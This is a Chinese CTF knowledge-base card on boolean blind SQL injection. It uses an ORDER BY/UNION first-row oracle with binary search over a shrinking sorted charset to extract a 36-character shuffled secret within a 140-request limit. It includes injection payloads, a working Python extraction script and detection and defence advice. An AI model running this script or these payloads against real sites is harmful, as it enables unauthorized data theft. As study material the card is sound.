---
id: web-generic-sqli-blind-bisect-shrinking-charset-permutation-request-quota
title: 盲注配额受限 + 无放回随机排列：已中字符从有序候选集删除并二分，把 36 位提取压进 140 次访问上限（Σlog2(k)≈138）
type: scenario
domain: web
path: web/generic/sqli
technique: blind-bisect-shrinking-charset-quota-optimization
tags:
- sqli
- blind
- boolean-blind
- binary-search
- charset
- permutation
- request-quota
- php
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1501
  verified_at: '2026-12-22T02:57:16+08:00'
  notes: 已对照原文全文核对：未知列名 ORDER BY+UNION limit 0,1 首行回显布尔 oracle、str_shuffle 无放回排列、profile 访问超 140 次重置、二分+删字符 Σlog2(k)≈138 算法与原文脚本一致；已修正 str_shuffle 字面量为原文的 1234567890... 并注明脚本按升序整理为 0123456789...；线性 1296 已注明为最坏上界；原文外链截图未下载，依据正文文字与代码核对；平台名与题名未入卡。
url: /docs/web/generic/sqli/web-generic-sqli-blind-bisect-shrinking-charset-permutation-request-quota/
draft: false
kb_aliases:
- 盲注二分法次数配额优化
- 字符不放回二分爆破
- str_shuffle 排列二分盲注
- 140 次访问上限内爆 36 位
- 有序字符集二分 + 删除已中字符
- 盲注比对复杂度 sum(log2(k))
---

## 一句话结论

当盲注数据是由 `str_shuffle("1234567890abcdefghijklmnopqrstuvwxyz")` 这类字符集的无放回随机排列生成（原文脚本按 ASCII 升序把候选集整理为 `0123456789abc...xyz`）、且页面访问次数有硬上限（原文访问超过 140 次即重置该值）时，用字典序比较型 oracle（如 `union select ... order by 4 limit 0,1` 的首行回显翻转）对剩余有序字符集做二分，并在每一位命中后把该字符从候选集删除，可把 36 位全排列的提取压到 `Σ_{k=1}^{36} log2(k) ≈ 138` 次请求，刚好落在配额内；单纯线性扫描或不做「不放回」收缩的二分都会超限。

## 原理

- **oracle 是单调的“大于”比较**：把猜测串放进排序键所在的列（原文第 4 列）并 `order by 4 limit 0,1`，让 UNION 造的行与原记录行按第 4 列升序比较；页面只回显排序后的第一行。猜测串 `> 真实值` 时原记录排前（回显原记录字段），`≤` 时 UNION 行排前（回显自定义标记）——于是对单个字符可用二分查找而不是 37 次线性枚举。
- **为什么能二分**：字符集 `0123456789abc...xyz` 恰好是 ASCII 升序（数字 `0x30-0x39` 在字母 `0x61-0x7a` 之前），MySQL 字符串按字符序比较，而猜测串的前缀已等于真实值前缀，因此第 i 位字符的大小关系与整串比较方向一致，谓词在候选下标上单调。
- **为什么必须利用“不放回”**：`str_shuffle` 是洗牌——每个字符只用一次，得到的是字符集的排列。已确定的字符不可能再出现在后续位，把它从候选集 `string` 中 `replace` 掉后，字符集长度从 36 递减到 1；二分次数从每字符固定 `log2(36)≈5.2` 降为 `log2(k)`，总次数 `Σ_{k=1}^{36} log2(k) = log2(36!) ≈ 138`（原文按 `N·(1/2)^x = 1` 的对数关系推导）。不做删除的二分实测约 193 次，线性扫描则远超 140 次，都会触发重置。
- **预算与重置**：源码显示每次访问 `profile.php` 累加计数，超过 140 次就重置数据库里的目标值；因此必须在 140 次内完成全部 36 位，否则前面结果作废。随机性导致实际次数在 138 上下小幅波动，原文脚本正好用满 140 次未重置。
- **同一位的边界**：前缀相等时较短串排在较长串之前（`'abc' < 'abcd'`），所以猜测串为“前缀+候选字符”时，`≤` 判定天然包含“该位恰好相等”的情况，二分收敛到真实字符的下标。

## 触发条件

- 存在单调比较型盲注 oracle（如 ORDER BY+UNION 排序首行回显翻转；其他字典序比较通道亦可）。
- 目标值由已知字符集的**无放回随机排列**生成（如 PHP `str_shuffle`），字符集本身按 ASCII 升序排列。
- 存在与请求次数挂钩的硬限制（原文 140 次后重置目标值），迫使在预算内完成提取。
- 字符在整个值内不重复，且字符集包含所有可能字符（否则二分的下界不变量不成立，需要扩展到字符集外/换方法）。

## 利用步骤

1. 确认 oracle：已知一个有效记录 id，构造 `id=157 union select 1,'no',3,'<guess>',5 order by 4 limit 0,1--+`，换大/小猜测观察回显是否翻转（原记录行在前 ⇔ guess > 真实值）。
2. 确认目标值生成方式：源码/现象表明为 `str_shuffle(有序字符集)`（每位不重复），并确认访问次数上限（如 140 次后重置）。
3. 维护 `prefix` 与候选集 `chars`（初始为有序字符集）；对每一位，设 `lo=0, hi=len(chars)-1`，取 `mid=(lo+hi)//2`，用 `prefix+chars[mid]` 发请求。
4. 若回显显示原记录行（`guess > 真实值`）则 `hi = mid-1`；否则 `lo = mid`；`lo == hi` 时 `prefix += chars[lo]`，并从 `chars` 中删除该字符。
5. 重复 36 次，脚本自动统计请求数，落在 `Σlog2(k) ≈ 138`，不触发重置；输出即完整目标串。
6. 把目标串用于后续兑换/验证（原文用它配合验证码条件拿 flag）。

## PoC

```python
import requests

base = "http://target/profile.php"
cookies = {"PHPSESSID": "<sid>"}
rec_id = "157"                                   # 能命中一条真实记录的 id
chars = "0123456789abcdefghijklmnopqrstuvwxyz"   # 有序字符集（ASCII 升序）
prefix = ""
MARK = "admin"                                   # 原记录被回显时页面出现的字段（按目标替换）

s = requests.Session()
for _ in range(36):                              # 36 位全排列
    lo, hi = 0, len(chars) - 1
    while lo < hi:
        mid = (lo + hi) // 2
        guess = prefix + chars[mid]
        inj = f"{rec_id} union select 1,'no',3,'{guess}',5 order by 4 limit 0,1--+"
        r = s.get(base, params={"id": inj}, cookies=cookies)
        if MARK in r.text:                       # 原行排前 <=> guess > 真实值
            hi = mid - 1
        else:
            lo = mid
    prefix += chars[lo]
    chars = chars.replace(chars[lo], "")         # 不放回：删掉已中字符
    print(len(prefix), prefix, "remaining:", len(chars))
```

```text
# 请求数：Σ_{k=1}^{36} log2(k) = log2(36!) ≈ 138，原文脚本实测恰好 140 次未触发重置
# 对比：线性枚举最坏 36 字符 × 36 位 = 1296 次；不删字符的二分实测约 193 次，均超配额
```

## 变体与关联

- **同 sink 既有卡（对比对象）**：[[web-generic-sqli-union-row-order-by-sort-first-row-echo-blind]]（ORDER BY 排序首行回显 oracle 的通用卡，步骤 7 提到“可对 c 二分约 7 次/字符”）、[[web-generic-sqli-order-by-union-lexicographic-blind]]（登录表单 ORDER BY 3 UNION 候选线性枚举版）、[[web-generic-sqli-mysql-derived-table-ordinal-column-alias]]（未知列名的另一路解法）。
- **本卡独有贡献**：目标值为 `str_shuffle` 无放回排列 → 命中即删字符使候选集单调缩小；叠加页面访问次数硬上限 → 必须按 `Σlog2(k)` 做预算规划；给出可直接套用的二分+字符删除脚本与复杂度边界（不删字符二分 193 次、线性 1296 次均超 140）。
- **变体**：字符集非 ASCII 升序时需按 collation 先排序；值可含重复字符时“删字符”不成立，退回逐位二分；字符集外字符可用排序扩展（前置 `!`/`-` 等）或改用 `ascii()` 比较。
- **关联**：[[ctf-web-blind-sqli-session-limit-proxy-ip-token]]（另一类“绕过次数限制”的思路——重置会话计数而非压缩请求数）。

## 检测与防御

- **检测**：`id` 参数出现 `union`、`order by`、`limit 0,1`、`--` 组合且同一会话在短时间内以固定间隔重复请求；访问计数接近上限时集中出现二分式 payload（猜测串长度逐位增长、字符来自同一有序字符集）；响应在“原记录字段”与固定标记间密集翻转。
- **防御**：参数化查询并强制 `id` 为整数；不要把随机值仅靠“访问次数重置”当防护（改为每次重置秘密/一次性令牌或速率限制+验证码）；随机秘密生成用 `random_bytes`/CSPRNG，不用 `str_shuffle`（基于 `rand` 的伪随机）；对同一账号的高频绑定查询限速并告警。
